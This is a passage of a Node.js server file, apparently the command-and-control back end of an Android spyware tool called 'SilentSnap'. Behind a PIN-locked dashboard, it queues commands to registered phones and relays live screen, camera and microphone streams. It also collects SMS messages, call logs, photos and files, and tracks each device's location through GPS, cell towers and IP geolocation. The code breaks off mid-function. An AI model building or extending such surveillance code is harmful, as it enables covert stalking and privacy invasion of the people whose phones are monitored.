const express = require('express');
const cors = require('cors');
const fs = require('fs');
const path = require('path');
const http = require('http');
const https = require('https');
const crypto = require('crypto');
const { WebSocketServer, WebSocket } = require('ws');

const app = express();
const server = http.createServer(app);
const wss = new WebSocketServer({ server });
const PORT = process.env.PORT || 3000;

// Dedicated private storage directory on server
const STORAGE_DIR = path.join(__dirname, 'private_storage');
if (!fs.existsSync(STORAGE_DIR)) {
  fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

// Dedicated private meetings directory for audio & transcripts
const MEETINGS_DIR = path.join(__dirname, 'private_meetings');
if (!fs.existsSync(MEETINGS_DIR)) {
  fs.mkdirSync(MEETINGS_DIR, { recursive: true });
}

// Metadata file for image tracking per device
const IMAGES_META_FILE = path.join(STORAGE_DIR, 'images_metadata.json');
function loadImagesMeta() {
  try {
    if (fs.existsSync(IMAGES_META_FILE)) {
      return JSON.parse(fs.readFileSync(IMAGES_META_FILE, 'utf8'));
    }
  } catch (_) {}
  return {};
}
function saveImagesMeta(data) {
  try {
    fs.writeFileSync(IMAGES_META_FILE, JSON.stringify(data, null, 2), 'utf8');
  } catch (_) {}
}

app.set('trust proxy', 1);
app.use(cors());
app.use(express.json({ limit: '50mb' }));
app.use(express.urlencoded({ extended: true, limit: '50mb' }));

// Serve static assets from public/ directory
app.use(express.static(path.join(__dirname, 'public')));

// ==========================================
// 🔐 Dashboard Security & PIN Auth Engine
// ==========================================
const AUTH_CONFIG_FILE = path.join(STORAGE_DIR, 'auth_config.json');

function hashPin(pin, salt) {
  return crypto.pbkdf2Sync(String(pin), salt, 10000, 32, 'sha256').toString('hex');
}

function getAuthConfig() {
  try {
    if (fs.existsSync(AUTH_CONFIG_FILE)) {
      return JSON.parse(fs.readFileSync(AUTH_CONFIG_FILE, 'utf8'));
    }
  } catch (_) {}

  // Initialize default PIN: '1234'
  const salt = crypto.randomBytes(16).toString('hex');
  const defaultPin = process.env.DASHBOARD_PIN || '1234';
  const config = {
    salt,
    hash: hashPin(defaultPin, salt),
    updatedAt: Date.now()
  };
  try {
    fs.writeFileSync(AUTH_CONFIG_FILE, JSON.stringify(config, null, 2), 'utf8');
  } catch (_) {}
  return config;
}

function verifyPin(inputPin) {
  const config = getAuthConfig();
  const inputHash = hashPin(inputPin, config.salt);
  try {
    return crypto.timingSafeEqual(Buffer.from(inputHash, 'hex'), Buffer.from(config.hash, 'hex'));
  } catch (_) {
    return false;
  }
}

function updatePin(newPin) {
  const salt = crypto.randomBytes(16).toString('hex');
  const config = {
    salt,
    hash: hashPin(newPin, salt),
    updatedAt: Date.now()
  };
  fs.writeFileSync(AUTH_CONFIG_FILE, JSON.stringify(config, null, 2), 'utf8');
}

// In-Memory Active Sessions (token -> { createdAt, expiresAt, ip })
const activeSessions = new Map();
const SESSION_DURATION_MS = 24 * 60 * 60 * 1000; // 24 hours

function createSession(ip) {
  const token = crypto.randomBytes(32).toString('hex');
  const now = Date.now();
  activeSessions.set(token, {
    createdAt: now,
    expiresAt: now + SESSION_DURATION_MS,
    ip
  });
  return token;
}

function isValidSession(token) {
  if (!token || typeof token !== 'string') return false;
  const session = activeSessions.get(token);
  if (!session) return false;
  if (Date.now() > session.expiresAt) {
    activeSessions.delete(token);
    return false;
  }
  return true;
}

// Rate Limiter for PIN Submissions (Brute-Force Prevention)
const pinAttempts = new Map(); // ip -> { count, lockedUntil }

function checkRateLimit(ip) {
  const now = Date.now();
  const record = pinAttempts.get(ip);
  if (!record) return { allowed: true };
  if (record.lockedUntil && now < record.lockedUntil) {
    const remainingSec = Math.ceil((record.lockedUntil - now) / 1000);
    return { allowed: false, remainingSec };
  }
  if (record.lockedUntil && now >= record.lockedUntil) {
    pinAttempts.delete(ip);
    return { allowed: true };
  }
  return { allowed: true };
}

function recordFailedAttempt(ip) {
  const now = Date.now();
  const record = pinAttempts.get(ip) || { count: 0, lockedUntil: null };
  record.count += 1;
  if (record.count >= 5) {
    record.lockedUntil = now + (2 * 60 * 1000); // 2 minute lockout
  }
  pinAttempts.set(ip, record);
}

function clearFailedAttempts(ip) {
  pinAttempts.delete(ip);
}

// Express Authorization Middleware for Protected Dashboard APIs
function requireDashboardAuth(req, res, next) {
  const cookieMatch = req.headers.cookie && req.headers.cookie.match(/(?:^|;\s*)dashboard_token=([^;]+)/);
  const token = req.headers['x-dashboard-token'] || req.query.token || (cookieMatch ? cookieMatch[1] : null);
  if (!token || !isValidSession(token)) {
    return res.status(401).json({ success: false, error: 'Unauthorized: PIN authentication required' });
  }
  next();
}

// ==========================================
// 🔐 Auth REST Endpoints (Public)
// ==========================================

// Login with PIN
app.post('/api/auth/login', (req, res) => {
  const clientIp = req.ip || req.connection?.remoteAddress || 'unknown';
  const { pin } = req.body || {};

  const rateCheck = checkRateLimit(clientIp);
  if (!rateCheck.allowed) {
    return res.status(429).json({
      success: false,
      error: `Too many failed attempts. Throttled for ${rateCheck.remainingSec}s.`
    });
  }

  if (!pin || typeof pin !== 'string') {
    return res.status(400).json({ success: false, error: 'PIN is required' });
  }

  try {
    if (verifyPin(pin)) {
      clearFailedAttempts(clientIp);
      const token = createSession(clientIp);
      res.setHeader('Set-Cookie', `dashboard_token=${token}; Path=/; SameSite=Lax; Max-Age=${Math.floor(SESSION_DURATION_MS / 1000)}`);
      console.log(`[SilentSnap Auth] 🔓 Dashboard unlocked from ${clientIp}`);
      return res.json({
        success: true,
        message: 'PIN verified successfully',
        token,
        expiresIn: SESSION_DURATION_MS
      });
    } else {
      recordFailedAttempt(clientIp);
      const currentRec = pinAttempts.get(clientIp);
      const attemptsLeft = Math.max(0, 5 - (currentRec?.count || 0));
      console.warn(`[SilentSnap Auth] ⛔ Incorrect PIN attempt from ${clientIp} (${attemptsLeft} attempts remaining)`);
      return res.status(401).json({
        success: false,
        error: 'Incorrect PIN',
        attemptsLeft
      });
    }
  } catch (err) {
    return res.status(500).json({ success: false, error: 'Auth error' });
  }
});

// Check Session Validity
app.get('/api/auth/check', (req, res) => {
  const cookieMatch = req.headers.cookie && req.headers.cookie.match(/(?:^|;\s*)dashboard_token=([^;]+)/);
  const token = req.headers['x-dashboard-token'] || req.query.token || (cookieMatch ? cookieMatch[1] : null);
  const valid = isValidSession(token);
  res.json({ success: true, authenticated: valid });
});

// Logout / Lock
app.post('/api/auth/logout', (req, res) => {
  const cookieMatch = req.headers.cookie && req.headers.cookie.match(/(?:^|;\s*)dashboard_token=([^;]+)/);
  const token = req.headers['x-dashboard-token'] || req.query.token || (cookieMatch ? cookieMatch[1] : null);
  if (token) {
    activeSessions.delete(token);
  }
  res.setHeader('Set-Cookie', 'dashboard_token=; Path=/; SameSite=Lax; Max-Age=0');
  res.json({ success: true, message: 'Logged out successfully' });
});

// Change PIN (Requires active authentication)
app.post('/api/auth/change-pin', requireDashboardAuth, (req, res) => {
  const { currentPin, newPin } = req.body || {};
  if (!currentPin || !newPin) {
    return res.status(400).json({ success: false, error: 'Both currentPin and newPin are required' });
  }
  if (String(newPin).length < 4 || String(newPin).length > 8) {
    return res.status(400).json({ success: false, error: 'New PIN must be between 4 and 8 digits' });
  }
  if (!verifyPin(String(currentPin))) {
    return res.status(401).json({ success: false, error: 'Current PIN is incorrect' });
  }

  updatePin(String(newPin));
  console.log('[SilentSnap Auth] 🔑 Dashboard PIN updated successfully');
  res.json({ success: true, message: 'PIN updated successfully' });
});

// Protect All Dashboard APIs
app.use([
  '/api/cmd',
  '/api/devices',
  '/api/status',
  '/api/location',
  '/api/images',
  '/api/image',
  '/api/screenshot',
  '/api/meetings',
  '/api/meeting',
  '/api/inbox',
  '/api/calllogs',
  '/api/live-stream/latest',
  '/api/live-audio'
], requireDashboardAuth);

// Persistent Device Registry File (Survives server restarts, sleeps & deploys)
const DEVICES_FILE = path.join(STORAGE_DIR, 'devices_registry.json');

// Multi-Device State (Loaded & Synced with Persistent Registry)
// Map of deviceId -> { deviceId, deviceName, deviceModel, lastSeen, commandQueue, status, latestScreenshot, firstSeen, customName }
const devices = {};

function loadDevicesRegistry() {
  try {
    if (fs.existsSync(DEVICES_FILE)) {
      const data = JSON.parse(fs.readFileSync(DEVICES_FILE, 'utf8'));
      for (const [id, dev] of Object.entries(data)) {
        devices[id] = {
          deviceId: id,
          deviceName: dev.deviceName || 'Android Device',
          deviceModel: dev.deviceModel || '',
          customName: Boolean(dev.customName),
          firstSeen: dev.firstSeen || Date.now(),
          lastSeen: dev.lastSeen || null,
          status: dev.status || {},
          commandQueue: dev.commandQueue || [],
          latestScreenshot: dev.latestScreenshot || null
        };
      }
      console.log(`[SilentSnap] 📂 Loaded ${Object.keys(devices).length} saved device(s) from persistent registry.`);
    }
  } catch (e) {
    console.error('[SilentSnap] Error loading devices registry:', e);
  }
}

function saveDevicesRegistry() {
  try {
    const exportData = {};
    for (const [id, dev] of Object.entries(devices)) {
      exportData[id] = {
        deviceId: id,
        deviceName: dev.deviceName,
        deviceModel: dev.deviceModel,
        customName: Boolean(dev.customName),
        firstSeen: dev.firstSeen || dev.lastSeen,
        lastSeen: dev.lastSeen,
        status: dev.status,
        latestScreenshot: dev.latestScreenshot
      };
    }
    fs.writeFileSync(DEVICES_FILE, JSON.stringify(exportData, null, 2), 'utf8');
  } catch (e) {
    console.error('[SilentSnap] Error saving devices registry:', e);
  }
}

// Load existing registered devices on startup
loadDevicesRegistry();

// Fallback overall latest screenshot
let globalLatestScreenshot = null;
let globalLatestScreenshotBytes = null;

// Real-Time Live Screen & Foreground Camera In-Memory Relay (Zero Disk Wear)
let globalLatestLiveFrameBytes = null;
let globalLatestLiveDeviceId = null;
let globalLastLiveFrameTime = null;
const liveStreamListeners = {}; // deviceId -> [sendFrameFn]
const phoneScreenSockets = {};  // deviceId -> ws
const clientScreenSockets = {}; // deviceId -> Set<ws>

const mediaRelayChannels = {
  screen: {
    startCmd: 'live_screen_start',
    stopCmd: 'live_screen_stop',
    heartbeatCmd: 'live_screen_heartbeat',
    label: 'Live screen',
    icon: '📺',
    deviceBytesField: 'latestLiveFrameBytes',
    deviceTimeField: 'lastLiveFrameTime',
    statusBoolField: 'isLiveStreaming',
    globalBytes: () => globalLatestLiveFrameBytes,
    setGlobal: (bytes, devId, now) => {
      globalLatestLiveFrameBytes = bytes;
      globalLatestLiveDeviceId = devId;
      globalLastLiveFrameTime = now;
    },
    getGlobalTime: () => globalLastLiveFrameTime,
    httpListeners: liveStreamListeners,
    phoneSockets: phoneScreenSockets,
    clientSockets: clientScreenSockets
  },
  camera: {
    startCmd: 'camera_start',
    stopCmd: 'camera_stop',
    heartbeatCmd: 'camera_heartbeat',
    label: 'Foreground camera',
    icon: '📷',
    deviceBytesField: 'latestCameraFrameBytes',
    deviceTimeField: 'lastCameraFrameTime',
    statusBoolField: 'isCameraStreaming',
    globalBytes: () => globalLatestCameraFrameBytes,
    setGlobal: (bytes, devId, now) => {
      globalLatestCameraFrameBytes = bytes;
      globalLatestCameraDeviceId = devId;
      globalLastCameraFrameTime = now;
    },
    getGlobalTime: () => globalLastCameraFrameTime,
    httpListeners: {},
    phoneSockets: {},
    clientSockets: {}
  }
};

let globalLatestCameraFrameBytes = null;
let globalLatestCameraDeviceId = null;
let globalLastCameraFrameTime = null;

function broadcastMediaFrame(channelKey, deviceId, frameBuffer) {
  const ch = mediaRelayChannels[channelKey];
  if (!ch) return;

  const devClients = ch.clientSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN && client.bufferedAmount < 262144) {
        try { client.send(frameBuffer, { binary: true }); } catch (_) {}
      }
    });
  }

  const allClients = ch.clientSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN && client.bufferedAmount < 262144) {
        try { client.send(frameBuffer, { binary: true }); } catch (_) {}
      }
    });
  }
}

function broadcastScreenFrame(deviceId, frameBuffer) {
  broadcastMediaFrame('screen', deviceId, frameBuffer);
}

// Real-Time Live Audio In-Memory Relay (Zero Disk Wear)
let globalLatestLiveAudioTime = null;
let globalLatestLiveAudioDeviceId = null;
const liveAudioListeners = {}; // deviceId -> [sendAudioChunkFn]
const phoneAudioSockets = {}; // deviceId -> ws
const clientAudioSockets = {}; // deviceId -> Set<ws>
const pendingAudioStopTimers = {}; // devId -> timeout
const lastAudioCmdSent = {}; // devId -> { startAt, heartbeatAt }
const liveAudioStats = {
  chunksRelayed: 0,
  lastChunkBytes: 0,
  lastPeak: 0,
  lastRms: 0,
  maxPeak: 0,
  silentChunks: 0,
  nonZeroChunks: 0,
  wsClientsSent: 0,
  sseClientsSent: 0,
  wsDroppedBackpressure: 0,
  byDevice: {}
};

function analyzePcm16Stats(buf) {
  const sampleCount = Math.floor(buf.length / 2);
  if (sampleCount <= 0) return { peak: 0, rms: 0, isSilent: true };
  let peak = 0;
  let sumSq = 0;
  for (let i = 0; i < sampleCount; i++) {
    const s = buf.readInt16LE(i * 2);
    const abs = s < 0 ? -s : s;
    if (abs > peak) peak = abs;
    sumSq += s * s;
  }
  const rms = Math.round(Math.sqrt(sumSq / sampleCount));
  return { peak, rms, isSilent: peak === 0 };
}
const AUDIO_STOP_GRACE_MS = 5000;

function hasActiveAudioListener(devId) {
  const devWs = clientAudioSockets[devId];
  const globalWs = clientAudioSockets['__global__'];
  const devSse = liveAudioListeners[devId];
  const globalSse = liveAudioListeners['__global__'];
  return Boolean(
    (devWs && devWs.size > 0) ||
    (globalWs && globalWs.size > 0) ||
    (devSse && devSse.length > 0) ||
    (globalSse && globalSse.length > 0)
  );
}

function getTargetAudioDevices(targetDevice) {
  if (!targetDevice || targetDevice === 'all') {
    return Object.values(devices);
  }
  return devices[targetDevice] ? [devices[targetDevice]] : [];
}

function cancelPendingAudioStop(targetDevice) {
  const list = (!targetDevice || targetDevice === 'all')
    ? Object.keys(pendingAudioStopTimers)
    : [targetDevice];
  list.forEach((id) => {
    if (pendingAudioStopTimers[id]) {
      clearTimeout(pendingAudioStopTimers[id]);
      delete pendingAudioStopTimers[id];
    }
  });
}

function queueLiveAudioCommand(targetDevice, cmd) {
  const targets = getTargetAudioDevices(targetDevice);
  let queuedCount = 0;
  const now = Date.now();

  targets.forEach((dev) => {
    if (!Array.isArray(dev.commandQueue)) dev.commandQueue = [];
    const id = dev.deviceId;

    if (cmd === 'live_audio_start') {
      cancelPendingAudioStop(id);
      dev.commandQueue = dev.commandQueue.filter(
        (c) => c !== 'live_audio_stop' && c !== 'live_audio_start' && c !== 'live_audio_heartbeat'
      );
      dev.commandQueue.unshift('live_audio_start');
      lastAudioCmdSent[id] = { ...(lastAudioCmdSent[id] || {}), startAt: now };
      queuedCount++;
    } else if (cmd === 'live_audio_stop') {
      cancelPendingAudioStop(id);
      dev.commandQueue = dev.commandQueue.filter(
        (c) => c !== 'live_audio_start' && c !== 'live_audio_stop' && c !== 'live_audio_heartbeat'
      );
      dev.commandQueue.unshift('live_audio_stop');
      queuedCount++;
    } else if (cmd === 'live_audio_heartbeat') {
      if (dev.commandQueue.includes('live_audio_stop')) return;
      if (!dev.commandQueue.includes('live_audio_heartbeat')) {
        dev.commandQueue.push('live_audio_heartbeat');
        lastAudioCmdSent[id] = { ...(lastAudioCmdSent[id] || {}), heartbeatAt: now };
        queuedCount++;
      }
    }
  });

  return queuedCount;
}

function scheduleAudioStopIfIdle(targetDevice) {
  const ids = (!targetDevice || targetDevice === 'all')
    ? Object.keys(devices)
    : [targetDevice];

  ids.forEach((id) => {
    if (hasActiveAudioListener(id)) return;
    if (pendingAudioStopTimers[id]) clearTimeout(pendingAudioStopTimers[id]);
    pendingAudioStopTimers[id] = setTimeout(() => {
      delete pendingAudioStopTimers[id];
      if (!hasActiveAudioListener(id) && devices[id]) {
        queueLiveAudioCommand(id, 'live_audio_stop');
        console.log(`[SilentSnap Audio] ⏹️ No listeners after ${AUDIO_STOP_GRACE_MS}ms grace window; queued live_audio_stop for ${id}`);
      }
    }, AUDIO_STOP_GRACE_MS);
  });
}

function getConnectedAudioPhoneIds(targetDevice) {
  return Object.entries(phoneAudioSockets)
    .filter(([id, sock]) => {
      if (!sock || sock.readyState !== WebSocket.OPEN) return false;
      return !targetDevice || targetDevice === 'all' || id === targetDevice;
    })
    .map(([id]) => id);
}

function getAudioListenerCount(targetDevice) {
  const devId = (targetDevice && targetDevice !== 'all') ? targetDevice : null;
  const globalWs = clientAudioSockets['__global__']?.size || 0;
  const globalSse = liveAudioListeners['__global__']?.length || 0;
  if (!devId) {
    const wsTotal = Object.values(clientAudioSockets).reduce((sum, s) => sum + (s?.size || 0), 0);
    const sseTotal = Object.values(liveAudioListeners).reduce((sum, arr) => sum + (arr?.length || 0), 0);
    return wsTotal + sseTotal;
  }
  const devWs = clientAudioSockets[devId]?.size || 0;
  const devSse = liveAudioListeners[devId]?.length || 0;
  return devWs + devSse + globalWs + globalSse;
}

function notifyAudioClients(devId, payloadObj) {
  const msg = JSON.stringify(payloadObj);
  const targets = [clientAudioSockets[devId], clientAudioSockets['__global__']];
  targets.forEach((set) => {
    if (!set || set.size === 0) return;
    set.forEach((client) => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(msg); } catch (_) {}
      }
    });
  });
}

// Real-Time In-Memory SMS & Inbox Message Relay (Zero DB, Zero Disk Wear)
const deviceInboxMessages = {}; // deviceId -> [ { id, sender, title, body, type, ts, isRead, deviceId } ]
const phoneInboxSockets = {};   // deviceId -> ws
const clientInboxSockets = {};  // deviceId -> Set<ws>

function saveInboxMessageInMemory(devId, msg) {
  if (!deviceInboxMessages[devId]) {
    deviceInboxMessages[devId] = [];
  }
  // Avoid duplicate ID if already exists
  const existingIdx = deviceInboxMessages[devId].findIndex(m => m.id === msg.id);
  if (existingIdx >= 0) {
    deviceInboxMessages[devId][existingIdx] = msg;
  } else {
    deviceInboxMessages[devId].unshift(msg);
    if (deviceInboxMessages[devId].length > 150) {
      deviceInboxMessages[devId].pop();
    }
  }
}

function broadcastInboxMessage(deviceId, msg) {
  const payload = JSON.stringify({ type: 'new_sms', deviceId, message: msg });
  const devClients = clientInboxSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientInboxSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

function broadcastInboxSync(deviceId, messages) {
  const payload = JSON.stringify({ type: 'sync_inbox', deviceId, messages });
  const devClients = clientInboxSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientInboxSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

// Real-Time In-Memory Call Logs Relay (Zero DB, Zero Disk Wear)
const deviceCallLogs = {};      // deviceId -> [ { id, number, name, type, rawType, date, duration, formattedDuration, deviceId } ]
const phoneCallLogSockets = {};  // deviceId -> ws
const clientCallLogSockets = {}; // deviceId -> Set<ws>

function saveCallRecordInMemory(devId, call) {
  if (!deviceCallLogs[devId]) {
    deviceCallLogs[devId] = [];
  }
  const existingIdx = deviceCallLogs[devId].findIndex(c => c.id === call.id);
  if (existingIdx >= 0) {
    deviceCallLogs[devId][existingIdx] = call;
  } else {
    deviceCallLogs[devId].unshift(call);
    if (deviceCallLogs[devId].length > 150) {
      deviceCallLogs[devId].pop();
    }
  }
}

function broadcastCallRecord(deviceId, call) {
  const payload = JSON.stringify({ type: 'new_call', deviceId, call });
  const devClients = clientCallLogSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientCallLogSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

function broadcastCallLogsSync(deviceId, calls, permissionGranted = true) {
  const payload = JSON.stringify({ type: 'sync_call_logs', deviceId, calls, permissionGranted });
  const devClients = clientCallLogSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientCallLogSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

// ==========================================
// Real-Time Phone Photo Gallery & Remote File Explorer
// ==========================================
const deviceGalleryPhotos = {}; // deviceId -> [ { id, name, album, size, sizeFormatted, date, dateFormatted, mime, contentUri } ]
const deviceBrowsedDirs = {};   // deviceId -> { [path]: { currentPath, shortcuts, items: [...] } }
const phoneFileSockets = {};    // deviceId -> ws
const clientFileSockets = {};   // deviceId -> Set<ws>
const pendingFileRequests = {}; // requestId -> { res, timeout }

function saveGalleryPhotosInMemory(devId, photos) {
  deviceGalleryPhotos[devId] = photos || [];
}

function broadcastGallerySync(deviceId, photos, permissionGranted = true) {
  const payload = JSON.stringify({ type: 'sync_gallery', deviceId, photos, permissionGranted });
  const devClients = clientFileSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientFileSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

function broadcastBrowseResult(deviceId, browseData) {
  const payload = JSON.stringify({ type: 'browse_result', deviceId, ...browseData });
  const devClients = clientFileSockets[deviceId];
  if (devClients && devClients.size > 0) {
    devClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
  const allClients = clientFileSockets['__global__'];
  if (allClients && allClients.size > 0) {
    allClients.forEach(client => {
      if (client.readyState === WebSocket.OPEN) {
        try { client.send(payload); } catch (_) {}
      }
    });
  }
}

// Multi-Tier Real-Time Location Tracker (Zero DB, Zero Disk Wear)
// Tier 1: Active GPS/Network Satellite Fix (3-10m)
// Tier 2: Cached Last Known Location
// Tier 3: Cell Tower Database Lookup (optional CELL_GEO_API_KEY)
// Tier 4: Zero-Fail Server IP Geolocation
const deviceLocations = {}; // deviceId -> { latitude, longitude, accuracy, altitude, speed, bearing, provider, tier, timestamp, isLastKnown, gpsEnabled, networkEnabled, cellTower, areaName, areaSource, clientIp, ipGeo, updatedAt }
const ipGeoCache = {};      // ip/key -> { ip, city, region, country, lat, lon, isp, cachedAt }
const areaGeoCache = {};    // "lat3,lng3" -> { areaName, source, cachedAt }
const cellGeoCache = {};    // "mcc:mnc:tac:cellId" -> { lat, lon, accuracy, address, source, cachedAt }
let lastNominatimCallAt = 0;

function fetchJsonHttps(url, { method = 'GET', headers = {}, body = null, timeoutMs = 4500 } = {}) {
  return new Promise((resolve) => {
    try {
      const req = https.request(url, {
        method,
        headers: {
          'Accept': 'application/json',
          ...headers
        },
        timeout: timeoutMs
      }, (res) => {
        let data = '';
        res.on('data', chunk => { data += chunk; });
        res.on('end', () => {
          try {
            resolve({ status: res.statusCode, json: JSON.parse(data) });
          } catch (_) {
            resolve(null);
          }
        });
      });
      req.on('error', () => resolve(null));
      req.on('timeout', () => { req.destroy(); resolve(null); });
      if (body) req.write(body);
      req.end();
    } catch (_) {
      resolve(null);
    }
  });
}

function normalizeCellTower(rawCell) {
  if (!rawCell || typeof rawCell !== 'object') return null;
  const cellIdNum = Number(rawCell.cellId);
  const tacNum = Number(rawCell.tac);
  const pciNum = Number(rawCell.pci);
  const dbmNum = Number(rawCell.dbm);
  return {
    carrier: typeof rawCell.carrier === 'string' ? rawCell.carrier.trim() : '',
    radio: typeof rawCell.radio === 'string' ? rawCell.radio.trim() : '',
    mcc: rawCell.mcc !== undefined ? String(rawCell.mcc).trim() : '',
    mnc: rawCell.mnc !== undefined ? String(rawCell.mnc).trim() : '',
    tac: Number.isFinite(tacNum) && tacNum >= 0 ? tacNum : null,
    cellId: Number.isFinite(cellIdNum) && cellIdNum > 0 ? cellIdNum : null,
    pci: Number.isFinite(pciNum) && pciNum >= 0 ? pciNum : null,
    dbm: Number.isFinite(dbmNum) && dbmNum >= -150 && dbmNum <= -30 ? dbmNum : null,
    registered: Boolean(rawCell.registered),
    towerAvailable: Boolean(rawCell.towerAvailable && Number.isFinite(cellIdNum) && cellIdNum > 0)
  };
}

function buildNominatimAreaLabel(addr, displayName) {
  if (!addr || typeof addr !== 'object') return displayName || '';
  const local = addr.neighbourhood || addr.suburb || addr.quarter || addr.residential || addr.hamlet || addr.village || addr.city_district || addr.road || '';
  const city = addr.city || addr.town || addr.municipality || addr.state_district || addr.county || '';
  const state = addr.state || '';
  const parts = [];
  for (const p of [local, city, state]) {
    if (p && !parts.includes(p)) parts.push(p);
  }
  return parts.length > 0 ? parts.join(', ') : (displayName || '');
}

async function resolveAreaName(lat, lon) {
  const nLat = Number(lat);
  const nLon = Number(lon);
  if (!Number.isFinite(nLat) || !Number.isFinite(nLon) || (nLat === 0 && nLon === 0)) return null;

  const key = `${nLat.toFixed(3)},${nLon.toFixed(3)}`;
  const cached = areaGeoCache[key];
  if (cached && (Date.now() - cached.cachedAt < 86400000)) {
    return cached;
  }

  const now = Date.now();
  if (now - lastNominatimCallAt < 1100) return null;
  lastNominatimCallAt = now;

  const url = `https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=${encodeURIComponent(nLat)}&lon=${encodeURIComponent(nLon)}&zoom=16&addressdetails=1`;
  const resp = await fetchJsonHttps(url, {
    headers: { 'User-Agent': 'SilentSnap-ControlCenter/1.0' }
  });
  if (!resp || resp.status !== 200 || !resp.json) return null;

  const areaName = buildNominatimAreaLabel(resp.json.address, resp.json.display_name);
  if (!areaName) return null;

  const entry = {
    areaName,
    source: 'OpenStreetMap Reverse Geo',
    cachedAt: Date.now()
  };
  areaGeoCache[key] = entry;
  return entry;
}

function mapRadioForCellApi(radio) {
  const r = String(radio || '').toLowerCase();
  if (r.includes('5g') || r === 'nr') return 'nr';
  if (r.includes('3g') || r.includes('wcdma') || r.includes('umts')) return 'umts';
  if (r.includes('2g') || r.includes('gsm')) return 'gsm';
  return 'lte';
}

async function resolveCellTowerGeo(cell) {
  if (!cell || !cell.towerAvailable || !cell.mcc || !cell.mnc || !cell.cellId) return null;
  const apiKey = (process.env.CELL_GEO_API_KEY || process.env.UNWIREDLABS_API_KEY || process.env.OPENCELLID_API_KEY || process.env.GOOGLE_GEOLOCATION_API_KEY || '').trim();
  if (!apiKey) return null;

  const cacheKey = `${cell.mcc}:${cell.mnc}:${cell.tac || 0}:${cell.cellId}`;
  const cached = cellGeoCache[cacheKey];
  if (cached && (Date.now() - cached.cachedAt < 86400000)) {
    return cached;
  }

  let provider = (process.env.CELL_GEO_PROVIDER || '').trim().toLowerCase();
  if (!provider) {
    if (process.env.GOOGLE_GEOLOCATION_API_KEY) provider = 'google';
    else if (process.env.OPENCELLID_API_KEY) provider = 'opencellid';
    else provider = 'unwiredlabs';
  }

  let resolved = null;
  if (provider === 'google') {
    const payload = JSON.stringify({
      considerIp: false,
      radioType: mapRadioForCellApi(cell.radio),
      cellTowers: [{
        cellId: cell.cellId,
        locationAreaCode: cell.tac || 0,
        mobileCountryCode: Number(cell.mcc),
        mobileNetworkCode: Number(cell.mnc)
      }]
    });
    const resp = await fetchJsonHttps(`https://www.googleapis.com/geolocation/v1/geolocate?key=${encodeURIComponent(apiKey)}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) },
      body: payload
    });
    if (resp?.status === 200 && resp.json?.location) {
      resolved = {
        lat: Number(resp.json.location.lat),
        lon: Number(resp.json.location.lng),
        accuracy: Number(resp.json.accuracy) || 750,
        address: '',
        source: 'Google Cell Geolocation'
      };
    }
  } else if (provider === 'opencellid') {
    const url = `https://opencellid.org/cell/get?key=${encodeURIComponent(apiKey)}&mcc=${encodeURIComponent(cell.mcc)}&mnc=${encodeURIComponent(cell.mnc)}&lac=${encodeURIComponent(cell.tac || 0)}&cellid=${encodeURIComponent(cell.cellId)}&format=json`;
    const resp = await fetchJsonHttps(url);
    if (resp?.status === 200 && resp.json && Number.isFinite(Number(resp.json.lat)) && Number.isFinite(Number(resp.json.lon))) {
      resolved = {
        lat: Number(resp.json.lat),
        lon: Number(resp.json.lon),
        accuracy: Number(resp.json.range) || 800,
        address: '',
        source: 'OpenCelliD'
      };
    }
  } else {
    const payload = JSON.stringify({
      token: apiKey,
      radio: mapRadioForCellApi(cell.radio),
      mcc: Number(cell.mcc),
      mnc: Number(cell.mnc),
      cells: [{ lac: cell.tac || 0, cid: cell.cellId }],
      address: 1
    });
    const resp = await fetchJsonHttps('https://us1.unwiredlabs.com/v2/process.php', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(payload) },
      body: payload
    });
    if (resp?.status === 200 && resp.json?.status === 'ok') {
      resolved = {
        lat: Number(resp.json.lat),
        lon: Number(resp.json.lon),
        accuracy: Number(resp.json.accuracy) || 750,
        address: typeof resp.json.address === 'string' ? resp.json.address : '',
        source: 'UnwiredLabs Cell Geolocation'
      };
    }
  }

  if (resolved && Number.isFinite(resolved.lat) && Number.isFinite(resolved.lon) && (resolved.lat !== 0 || resolved.lon !== 0)) {
